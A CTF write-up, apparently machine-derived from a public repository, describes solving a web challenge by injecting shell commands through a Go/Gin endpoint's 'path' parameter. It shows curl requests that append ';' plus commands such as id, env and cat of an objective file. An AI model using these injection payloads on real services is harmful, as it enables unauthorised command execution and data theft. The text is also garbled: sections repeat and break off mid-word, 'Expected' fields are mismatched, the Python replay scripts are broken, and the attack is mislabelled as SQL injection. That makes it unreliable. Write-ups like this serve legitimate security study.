# Shell Company — Web Exploitation (challenge "Day 16", played event Day 25)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CE37C9CB27E75566`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-25/web-day-16-shell-company.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-25/web-day-16-shell-company.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

The challenge id is web-exploitation-day-16-shell-company. It is a Web Exploitation challenge: there is no downloadable artifact, only a live target site handed out in targets[]. Although the id reads "day-16", it was played on event Day 25 (2026-10-25, the day the web lane was catching up on its back-catalogue), and all evidence below is from the Day 25 attempt folders. Note on the scoreboard: there is no docs/retro/day-25/first-bloods.md yet (the day had only just been played when this write-up was produced), so the absolute first-solve times are not on file. What the retrospective (docs/retro/day-25/review.md) does record is each mode's gap behind our own first solve of the day: base +7:56.2, Time Trial +10:23.5, Mastery +11:31.2. Those gaps are the honest story here — this was the slowest lane of the day, and why is the subject of sections 4 and 7. The CORRECT times come from each mo

## Concept

The challenge id is web-exploitation-day-16-shell-company. It is a Web Exploitation challenge: there is no downloadable artifact, only a live target site handed out in targets[]. Although the id reads "day-16", it was played on event Day 25 (2026-10-25, the day the web lane was catching up on its back-catalogue), and all evidence below is from the Day 25 attempt folders. Note on the scoreboard: there is no docs/retro/day-25/first-bloods.md yet (the day had only just been played when this write-up was produced), so the absolute first-solve times are not on file. What the retrospective (docs/retro/day-25/review.md) does record is each mode's gap behind our own first solve of the day: base +7:56.2, Time Trial +10:23.5, Mastery +11:31.2. Those gaps are the honest story here — this was the slowest lane of the day, and why is the subject of sections 4 and 7. The CORRECT times come from each mo

## Objective

Reproduce the documented solution for Shell Company — Web Exploitation (challenge "Day 16", played event Day 25) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — recon: ask the app what it exposes
- Step 1 — recon: ask the app what it exposes (command 2)
- Step 2 — understand what the route does
- Step 2 — understand what the route does (command 2)

## Tools

curl, python, file

## Phases

### recon: Step 1 — recon: ask the app what it exposes

The app is a small Go/Gin service (the landing page title is "Worker Window · Gin"). It publishes its own route inventory: On our base variant this returned: The useful fields, all variant-specific in value but stable in meaning: feature_route — the endpoint that does the work. Base: /process-. In timed variants it was /execute- instead (same behaviour, different verb; see section 5). input_parameter — the query parameter it reads. Always path here (not q, name, input, host, ... — those are reje

```bash
TARGET=https://.2026.huntress.ctf.games
curl -s "$TARGET/api/clues"
```

**Expected:** returned: The useful fields, all variant-specific in value but stable in meaning: feature_route — the endpoint that does the work.

### recon: Step 1 — recon: ask the app what it exposes (command 2)

The app is a small Go/Gin service (the landing page title is "Worker Window · Gin"). It publishes its own route inventory: On our base variant this returned: The useful fields, all variant-specific in value but stable in meaning: feature_route — the endpoint that does the work. Base: /process-. In timed variants it was /execute- instead (same behaviour, different verb; see section 5). input_parameter — the query parameter it reads. Always path here (not q, name, input, host, ... — those are reje

Documented artifact:
{"current_role":"analyst","example_path":"/app/static","feature_route":"/process-38db5f",
 "framework":"Gin","input_parameter":"path"}

**Expected:** returned: The useful fields, all variant-specific in value but stable in meaning: feature_route — the endpoint that does the work.

### analysis: Step 2 — understand what the route does

Response (reflected, as JSON): The stdout is a single directory entry for the path you gave it, so the server is building a shell command of roughly the form sh -c "ls -ld " + and handing you the output. (The exact command and flags are *inferred*, not read from source: the one-line entry ending in /app/static fits ls -ld; our two agents' notes disagree on the flag — one wrote ls -ld, the other ls -la. What is actually proven is step 3: a shell evaluates your input, and it lands inside the argum

```bash
curl -s "$TARGET/process-38db5f?path=/app/static"
```

**Expected:** output.

### analysis: Step 2 — understand what the route does (command 2)

Response (reflected, as JSON): The stdout is a single directory entry for the path you gave it, so the server is building a shell command of roughly the form sh -c "ls -ld " + and handing you the output. (The exact command and flags are *inferred*, not read from source: the one-line entry ending in /app/static fits ls -ld; our two agents' notes disagree on the flag — one wrote ls -ld, the other ls -la. What is actually proven is step 3: a shell evaluates your input, and it lands inside the argum

Documented artifact:
{"effect":"worker_command_completed","ok":true,
 "stdout":"drwxr-xr-x 1 root root 62 ... /app/static"}

**Expected:** output.

### exploitation: Step 3 — confirm injection with a computed marker

Do not assume; prove a shell evaluates your input by making it compute something a literal string never would: t$((7*11))g → t77g only if a POSIX shell did the arithmetic. That is the confirmation. From the request logs, the working separators were ;, &&, |, and a newline, in a bare (unquoted) context. Two things bite and are worth remembering: $(...) and backtick command substitution returned HTTP 400 diagnostic_failed, not output. Use a plain separator, not a subshell. The whole sh -c must exi

```bash
curl -s "$TARGET/process-38db5f?path=/app/static;%20echo%20t\$((7*11))g"
# stdout ends with: t77g
```

**Expected:** returned HTTP 400 diagnostic_failed, not output.

### analysis: Step 4 — locate and read the proof

Enumerate a little, then read the file. The environment names the target directly: The last stdout contains the proof string (proof_ + 32 hex). The env step is the general, variant-proof way to find where the proof lives (OBJECTIVE_PATH); /run/huntress/ objective.txt is the concrete location and the sensible default to try first.

```bash
curl -s "$TARGET/process-38db5f?path=/app/static;%20id"     # uid=10001(arena) ...
curl -s "$TARGET/process-38db5f?path=/app/static;%20env"    # ... OBJECTIVE_PATH=/run/huntress/objective.txt
curl -s "$TARGET/process-38db5f?path=/app/static;%20cat%20/run/huntress/objective.txt"
```

### analysis: 8. Reproduce offline

The targets are gone and this write-up makes no Game Master request. You can replay the reasoning from the saved attempt. First copy the attempt out of the repo so nothing writes back into the saved folder: Confirm the task and the live route/param the recon feed advertised (base variant): See what the shipped Layer-1 hunter did (why it found no proof), and what the agents submitted and how the judge answered — proofs are redacted so no value is printed: Confirm the Mastery was a mixed bundle (t

```bash
cd ~/huntress-ctf
PY=~/huntress-ctf/.venv/bin/python
SRC=challenges/day-16/web-exploitation-day-16-shell-company
WORK=/tmp/shell-company-replay
rm -rf "$WORK" && mkdir -p "$WORK" && cp -R "$SRC" "$WORK/base"
```

**Expected:** # Layer-1 hunter result per mode (proof null on base/TT; 3 of 4 on mastery).
# "." is the base mode (its web_l1/ sits at the top of the folder).
for d in . time_trial mastery; do
  echo "== $WORK/base/$d =="
  $PY -I - "$WORK/base/$d" ", json.dumps(
            {k: r[k] for k in ("answer_id","proof","shape","requests","stopped","where")}))
        print(s)
PY
done 2>/dev/null

# Our submits and the judge's verdicts (values redacted)
for d in . time_trial mastery; do
  echo "== $WORK/base/$d =="
  $PY -I - "$WORK/base/$d/verdicts.jsonl" " if isinstance(x,str) and x.startswith("proof_") else x)
         for k,x in r["values"].items()}
    print(r["result"], r["ids"], v,

### analysis: 8. Reproduce offline (command 2)

The targets are gone and this write-up makes no Game Master request. You can replay the reasoning from the saved attempt. First copy the attempt out of the repo so nothing writes back into the saved folder: Confirm the task and the live route/param the recon feed advertised (base variant): See what the shipped Layer-1 hunter did (why it found no proof), and what the agents submitted and how the judge answered — proofs are redacted so no value is printed: Confirm the Mastery was a mixed bundle (t

```bash
$PY -I - "$WORK/base" <<'PY'
import sys, json
d = json.load(open(f"{sys.argv[1]}/start.json"))
print("prompt :", d["prompt"])
print("target :", d["targets"][0]["url"])
print("q/fmt  :", [(q["id"], q["answer_format"]["kind"]) for q in d["questions"]])
PY
```

**Expected:** # Layer-1 hunter result per mode (proof null on base/TT; 3 of 4 on mastery).
# "." is the base mode (its web_l1/ sits at the top of the folder).
for d in . time_trial mastery; do
  echo "== $WORK/base/$d =="
  $PY -I - "$WORK/base/$d" ", json.dumps(
            {k: r[k] for k in ("answer_id","proof","shape","requests","stopped","where")}))
        print(s)
PY
done 2>/dev/null

# Our submits and the judge's verdicts (values redacted)
for d in . time_trial mastery; do
  echo "== $WORK/base/$d =="
  $PY -I - "$WORK/base/$d/verdicts.jsonl" " if isinstance(x,str) and x.startswith("proof_") else x)
         for k,x in r["values"].items()}
    print(r["result"], r["ids"], v,

### analysis: 8. Reproduce offline (command 3)

The targets are gone and this write-up makes no Game Master request. You can replay the reasoning from the saved attempt. First copy the attempt out of the repo so nothing writes back into the saved folder: Confirm the task and the live route/param the recon feed advertised (base variant): See what the shipped Layer-1 hunter did (why it found no proof), and what the agents submitted and how the judge answered — proofs are redacted so no value is printed: Confirm the Mastery was a mixed bundle (t

```bash
$PY -I -c 'import base64; print(base64.b64decode("eyJzdGF0ZSI6ImNvbXBsZXRlZCJ9"))'
# b'{"state":"completed"}'  -- what every route returns once the origin is torn down
```

**Expected:** # Layer-1 hunter result per mode (proof null on base/TT; 3 of 4 on mastery).
# "." is the base mode (its web_l1/ sits at the top of the folder).
for d in . time_trial mastery; do
  echo "== $WORK/base/$d =="
  $PY -I - "$WORK/base/$d" ", json.dumps(
            {k: r[k] for k in ("answer_id","proof","shape","requests","stopped","where")}))
        print(s)
PY
done 2>/dev/null

# Our submits and the judge's verdicts (values redacted)
for d in . time_trial mastery; do
  echo "== $WORK/base/$d =="
  $PY -I - "$WORK/base/$d/verdicts.jsonl" " if isinstance(x,str) and x.startswith("proof_") else x)
         for k,x in r["values"].items()}
    print(r["result"], r["ids"], v,

## Lessons Learned

- The shipped hunter cannot do cmdi (biggest cost). The base sat for ~8 minutes with the
- A dead instance masquerades as blind injection. Helper 2 probed the base attempt *after
- Keep the exit code in mind. Early $(...)/backtick payloads just returned 400
- Variant verb rotation is free for us, fatal for the guard. /process- vs /execute

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-25/web-day-16-shell-company.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-25/web-day-16-shell-company.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
